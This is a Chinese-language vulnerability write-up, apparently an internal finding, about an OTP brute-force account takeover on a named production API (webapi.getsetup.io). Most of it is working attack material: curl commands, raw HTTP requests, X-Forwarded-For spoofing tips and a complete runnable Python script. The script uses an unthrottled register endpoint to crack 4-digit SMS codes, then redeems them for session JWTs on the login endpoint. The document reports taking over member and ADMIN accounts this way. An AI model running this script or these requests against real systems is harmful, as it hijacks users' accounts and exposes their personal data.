# getsetup webapi OTP 爆破 → 任意已知手机号接管真实账号会话（含 ADMIN scope）

> 目标：`https://webapi.getsetup.io`
> 入口：`/api/auth/otp/{send,verify}/{register,login}`
> 类型：认证绕过 / 短信 OTP 爆破 / 账号接管 / 未校验手机号归属建号
> 影响：任意已知真实手机号 → 完整会话 JWT（实测 MEMBER 与 ADMIN）；对未注册号码还可直接建号并取得该号绑定账号的会话，全程收不到短信

## 1. 成因（为什么 register 分支能当 oracle）

注册与登录取码是两条分支，但共用同一个 OTP 记录 `id`：

- `POST /api/auth/otp/send/register`：对**已存在**手机号也正常下发 OTP，返回 `OTP_SEND_SUCCESS` + `results.id`，**不**返回 `ACCOUNT_ALREADY_CREATED`；与 `send/login` 对同号返回**同一个 id**。
- `POST /api/auth/otp/verify/register`：先校验 OTP，校验通过后才 `INSERT` 新用户。
  - OTP 错 → `422 {"message":"INVALID_OTP"}`
  - OTP 对、但手机号已存在 → 撞 MySQL 唯一键 `users.users_phone_unique` → `500 {"message":"ERROR","error":{"code":"ER_DUP_ENTRY","sqlMessage":"Duplicate entry '...' for key 'users.users_phone_unique'"}}`
  - OTP 对、手机号不存在 → `200 {"message":"USER_AUTHENTICATION_SUCCESS", ...}` 并**直接建号**（见 §9）
- 因此对**已存在账号**：`非 INVALID_OTP 的那一发 = 正确码`，响应差异极其稳定。
- 该分支实测**零限速、零尝试上限**（20–60 并发、10k 发、72–145 req/s、0 次 RATE_LIMIT），4 位码空间 1 万种，1 分钟内可穷尽。
- `verify/login` 分支有限速（约 3 次/8 秒，`delayMillis` 递减），但拿到码后只需打一发。

即：用无保护的 register 分支当"验码器"，把码拿到受保护的 login 分支兑换会话。

## 2. 前置条件

1. 一个**真实已注册**用户的手机号。可由同族未授权接口 `POST /api/auth/check-email` 匿名取得明文 `phone`（见 KB `getsetup-webapi-check-email-unauth-account-enum`），也可来自任何合法来源的清单。
2. `X-Forwarded-For` 必须与号码归属国一致（服务端按 IP 判国家）：
   - IN 号 → `49.36.0.1` / `103.87.56.1`
   - US 号 → `8.8.8.8`
   - 不一致 → `400 BAD_REQUEST`
3. 请求体必须 `application/x-www-form-urlencoded`；JSON 一律 400。
4. 本机有 TUN/fake-IP/全局代理时 curl 加 `--noproxy '*'`，requests 设 `trust_env=False`，否则会拿到代理拦截页误判。
5. OTP 为 4 位数字，实际枚举空间是整数 `otp=0..9999`。带前导零的字符串 `"0000"` 会被 Joi 的 number 校验拒绝（`number.unsafe` 不生效），必须用整数形式提交。
6. `Origin` 头可带目标前端域（`https://www.getsetup.in` / `https://www.getsetup.io`），带上更贴近前端行为。

## 3. 最小复现（三步，针对已注册号）

### 3.1 取 id（注册分支，对已存在号同样成功）

```bash
curl -sk --noproxy '*' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Forwarded-For: 49.36.0.1' \
  --data-urlencode 'phone=+91XXXXXXXXXX' \
  --data-urlencode 'country=IN' \
  --data-urlencode 'firstName=QA' \
  --data-urlencode 'lastName=Probe' \
  https://webapi.getsetup.io/api/auth/otp/send/register
```

期望：

```json
{"message":"OTP_SEND_SUCCESS","results":{"id":"<OTP_RECORD_ID>"}}
```

用 `send/login` 对同一号码再发一次，应返回**同一个 id** —— 这是"register 与 login 共用记录"的直接证据。

### 3.2 爆破（verify/register，零限速）

```http
POST /api/auth/otp/verify/register HTTP/1.1
Host: webapi.getsetup.io
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 49.36.0.1

id=<OTP_RECORD_ID>&otp=1234
```

判读：

- 99%+ 的码 → `422 {"message":"INVALID_OTP"}`
- 正确码（已存在号）→ `500 {"message":"ERROR","error":{"code":"ER_DUP_ENTRY",...}}`
- 若号码**未注册**，正确码会 → `200` 并**真实建号**（见 §9），因此对真实用户号码做这一步前要确认号码确实已注册。

### 3.3 兑换会话（verify/login，只打一发）

```http
POST /api/auth/otp/verify/login HTTP/1.1
Host: webapi.getsetup.io
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 49.36.0.1

id=<OTP_RECORD_ID>&otp=<CRACKED_OTP>
```

期望：

```json
{"message":"USER_AUTHENTICATION_SUCCESS","results":{
  "token":"eyJhbGciOiJIUzI1NiIs...",
  "user":{"id":"<userId>","email":"<REDACTED>","first_name":"<First>","last_name":"<Last>",
          "phone":"+91XXXXXXXXXX","scope":["MEMBER"],"partnerScope":["<partnerId>"]}}}
```

返回的 JWT 已是该手机号所属真实账号的完整会话，可直接用于后续会员接口。命中管理员绑定时 `scope` 会变成 `["ADMIN"]`（见 §10）。

## 4. 可直接运行的脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
getsetup webapi OTP 爆破 -> 会话接管（仅限已授权目标）
用法:
  python otp_takeover.py --phone +91XXXXXXXXXX --country IN --xff 49.36.0.1
  python otp_takeover.py --phone +1XXXXXXXXXX --country US --xff 8.8.8.8 --workers 60
"""
import argparse, json, threading, time
import requests

BASE = "https://webapi.getsetup.io/api/auth/otp"
HDRS = {"Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": "Mozilla/5.0"}

def _post(sess, path, data, xff, timeout=20):
    h = dict(HDRS)
    h["X-Forwarded-For"] = xff
    r = sess.post(BASE + path, data=data, headers=h, timeout=timeout)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"_raw": r.text[:300]}

def send_register(sess, phone, country, xff):
    return _post(sess, "/send/register",
                 {"phone": phone, "country": country,
                  "firstName": "QA", "lastName": "Probe"}, xff)

def send_login(sess, phone, country, xff):
    return _post(sess, "/send/login", {"phone": phone, "country": country}, xff)

def verify_register(sess, oid, otp, xff):
    return _post(sess, "/verify/register",
                 {"id": oid, "otp": int(otp)}, xff)   # 必须整数，字符串 "0000" 被 Joi 拒

def verify_login(sess, oid, otp, xff):
    return _post(sess, "/verify/login",
                 {"id": oid, "otp": int(otp)}, xff)

def brute(oid, xff, workers=60, lo=0, hi=10000, out="brute.jsonl"):
    """返回候选正确码列表。已存在号码应恰好命中 1 条非 INVALID_OTP（500 ER_DUP_ENTRY）。"""
    todo = list(range(lo, hi))
    pos = [0]
    lock = threading.Lock()
    hits, done, rl = [], [0], [0]
    t0 = time.time()
    local = threading.local()

    def sess():
        if not hasattr(local, "s"):
            local.s = requests.Session()
            local.s.trust_env = False          # 忽略系统代理/TUN
        return local.s

    def worker():
        while True:
            with lock:
                if pos[0] >= len(todo):
                    return
                n = todo[pos[0]]
                pos[0] += 1
            try:
                st, j = verify_register(sess(), oid, n, xff)
            except Exception:
                time.sleep(0.3)
                continue
            msg = str(j.get("message", ""))
            with lock:
                done[0] += 1
            if st == 429 or msg == "RATE_LIMIT":
                with lock:
                    rl[0] += 1
                time.sleep(2)
                continue
            if msg != "INVALID_OTP":
                rec = {"otp": n, "status": st, "body": j}
                with lock:
                    hits.append(rec)
                    with open(out, "a", encoding="utf-8") as f:
                        f.write(json.dumps(rec, ensure_ascii=False) + "\n")
                print("[+] candidate:", rec, flush=True)

    ths = [threading.Thread(target=worker, daemon=True) for _ in range(workers)]
    for t in ths: t.start()
    for t in ths: t.join()
    print("[*] done=%d elapsed=%.1fs rps=%.1f rate_limit=%d hits=%d"
          % (done[0], time.time() - t0, done[0] / max(1e-9, time.time() - t0),
             rl[0], len(hits)))
    return hits

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--phone", required=True)
    ap.add_argument("--country", default="IN")
    ap.add_argument("--xff", required=True)
    ap.add_argument("--workers", type=int, default=60)
    ap.add_argument("--out", default="brute.jsonl")
    a = ap.parse_args()

    s = requests.Session(); s.trust_env = False
    st, j = send_register(s, a.phone, a.country, a.xff)
    print("[*] send/register:", st, j)
    oid = (j.get("results") or {}).get("id")
    if not oid:
        raise SystemExit("no otp record id; 检查 XFF 国家/Content-Type")

    st2, j2 = send_login(s, a.phone, a.country, a.xff)
    print("[*] send/login:", st2, j2)   # 期望同一个 id

    hits = brute(oid, a.xff, a.workers, out=a.out)
    if not hits:
        raise SystemExit("no candidate otp")

    # 只取第一条候选，login 分支有限速，勿重复打
    otp = hits[0]["otp"]
    st3, j3 = verify_login(s, oid, otp, a.xff)
    print("[*] verify/login:", st3, json.dumps(j3, ensure_ascii=False)[:2000])
    if j3.get("message") == "USER_AUTHENTICATION_SUCCESS":
        print("[+] TAKEOVER OK  otp=%04d" % otp)

if __name__ == "__main__":
    main()
```

## 5. 判据（缺一不可）

1. `send/register` 对已存在号码返回 `200 OTP_SEND_SUCCESS` 且带 `results.id`，且与 `send/login` 的 id 相同。
2. `verify/register` 10k 枚举中出现**恰好一条**非 `INVALID_OTP` 响应，且为 `500 ER_DUP_ENTRY`（错误信息里带唯一键名 `users.users_phone_unique`，说明 OTP 已过、在 INSERT 阶段撞键）。
3. 该码在 `verify/login` 上返回 `200 USER_AUTHENTICATION_SUCCESS`，`results.token` 可被解析出 `id/email/first_name/last_name/phone/scope`，且这些值与该手机号/账号一致（不是模板回显）。
4. 全程无 `RATE_LIMIT`/429（限速判否）。

## 6. 常见失败原因

| 现象 | 原因 |
|---|---|
| `400 BAD_REQUEST` | `X-Forwarded-For` 的国家与号码归属国不一致（IN 号配了 US IP，或漏发 XFF） |
| 全部 `400 Bad Request`（11 字节） | 用了 JSON body 或漏 `Content-Type: application/x-www-form-urlencoded` |
| `send/register` 无 `results.id` | 号码格式错（必须 E.164，带 `+` 与 `%2B` 编码），或该号被风控 |
| otp 报参数校验错误 | 用了 `"0000"` 这类带前导零的字符串，改传整数 `0..9999` |
| 10k 全 `INVALID_OTP` | id 过期/被新一次 send 覆盖；或号码未注册时 register 分支行为不同，重取 id 再跑 |
| 正确码在 login 报 `INVALID_OTP` | 两次 send 覆盖了同一记录的码，或码已过期（重新 send 会刷新，需重新爆破） |
| 枚举中突然大量 429 | 限速被触发（本环境未复现），退避后降并发 |

## 7. 证伪条件

- `verify/register` 出现 `RATE_LIMIT` 或延迟随失败次数递增；
- 或枚举出的候选码在 `verify/login` 上不被接受（说明 register 分支的 500 只是偶发错误而非"OTP 已验证"）；
- 或同一 id 在 verify/register 上的尝试次数被服务端计数封顶。

任一成立则本链条不成立。

## 8. 影响与边界

- **影响**：任意已知真实手机号 → 完整会话 JWT（账号接管）。JWT 内直接含 email、姓名、手机号、内部 userId、scope，可继续访问会员侧接口读取/修改数据；命中管理员绑定时 scope 为 ADMIN（§10）。
- **附带泄露**：匿名请求者可直接读到 MySQL 错误原文与唯一键名（`ER_DUP_ENTRY` / `users.users_phone_unique`），属于错误处理信息泄露。
- **边界/注意事项**：
  - 对**不存在**的号码爆破成功会真实创建账号并返回会话（§9），产生脏数据；测试应优先用 `+1 555-01xx` 等保留号段，对真实用户号码只在号码已注册时使用本链。
  - `verify/login` 约 3 次/8 秒限速，爆破必须走 `verify/register`；拿到码后 login 只打一发。
  - 4 位码空间小是前提（8 位以上不可行）。

## 9. 注册分支的另一面：不校验号码可达性/归属，未持有手机号也能建号（finding 1282）

对**未注册**号码，`verify/register` 在正确码上直接返回 `200` 并建号。用 `+1 555-01xx` 保留号段（永远收不到短信）验证：

```http
POST /api/auth/otp/send/register HTTP/1.1
Host: webapi.getsetup.io
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 8.8.8.8
Origin: https://www.getsetup.io

phone=%2B16505550103&country=US&firstName=Otp&lastName=Probe
```

响应：

```json
{"message":"OTP_SEND_SUCCESS","results":{"id":"<OTP_RECORD_ID>"}}
```

20 线程跑 `verify/register`，`otp=0..9999`：59.7 秒完成 10000 次（72.7 req/s），4341 次 `422 INVALID_OTP`、**0 次 RATE_LIMIT**；第 4342 次 `otp=4305` → `200`：

```json
{"message":"USER_AUTHENTICATION_SUCCESS","results":{
  "token":"eyJhbGciOiJIUzI1NiIs...",
  "user":{"id":"<userId>","phone":"+16505550103",
          "email":"+16505550103@temp.getsetup",
          "first_name":"Otp","country":"US","scope":["MEMBER"]}}}
```

判据/结论：

- 我方从未收到任何短信，账号仍建立成功 → 服务端只比对提交码与库内码，**不校验号码可达性/归属**。
- 邮箱被服务端按 `+<phone>@temp.<domain>` 自动生成，说明这是一条完整的"无主号码建号"路径。
- 与 §3 的区别：§3 针对已注册号（正确码 → 500 ER_DUP_ENTRY，避免建脏号）；本节针对未注册号（正确码 → 200 建号）。两者是同一个"无尝试上限 + 无速率限制 + 4 位码"的码值 oracle 的两种落点。

## 10. 权限面：同一 oracle 命中 ADMIN scope 账号（finding 1282）

对某真实员工绑定号（E.164 已脱敏）走登录分支取 id：

```http
POST /api/auth/otp/send/login HTTP/1.1
Host: webapi.getsetup.io
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 49.36.0.1
Origin: https://www.getsetup.in

phone=%2B91XXXXXXXXXX&country=IN
```

→ `200 {"message":"OTP_SEND_SUCCESS","results":{"id":"<OTP_RECORD_ID>"}}`

24 线程跑 `verify/register`（`otp=0..9999`）：85.9 req/s、0 次 RATE_LIMIT、0 次网络错误；唯一非 `INVALID_OTP` 为 `otp=7983` → `500 ER_DUP_ENTRY`（已注册号且 OTP 正确）。同一 id + 7983 投 `verify/login` → `200 USER_AUTHENTICATION_SUCCESS`，JWT 的 `scope` 字段为 `["ADMIN"]`。

结论/边界：

- 影响面不止普通会员：命中员工/管理员绑定号即拿到 ADMIN 会话。该会话理论上可用于用户管理/批量导出类端点（如 `/api/search-users`、`/api/admin/user/*`）。
- 本次预算内**未实测**这些下游端点，属"未验证"而非阴性；复用时先做只读探测并留负控。

## 11. 限速对照：register 分支漏加，而非全局风控

同一套 4 位码在 `verify/login` 上：

```
第 0、1 次 → 422 {"message":"INVALID_OTP"}
第 2 次起 → 422 {"message":"RATE_LIMIT","error":{"delayMillis":7694}}
后续       → delayMillis 5652 → 3606 → 1521（递减倒计时）
```

换 id、换 `X-Forwarded-For`、改号码书写变体均不能绕过 login 限速；而 `verify/register` 对同一 id 连续 10000 次全部正常处理、0 次 RATE_LIMIT。→ 限速/尝试上限只加在 login 校验分支，register 校验分支属实现遗漏。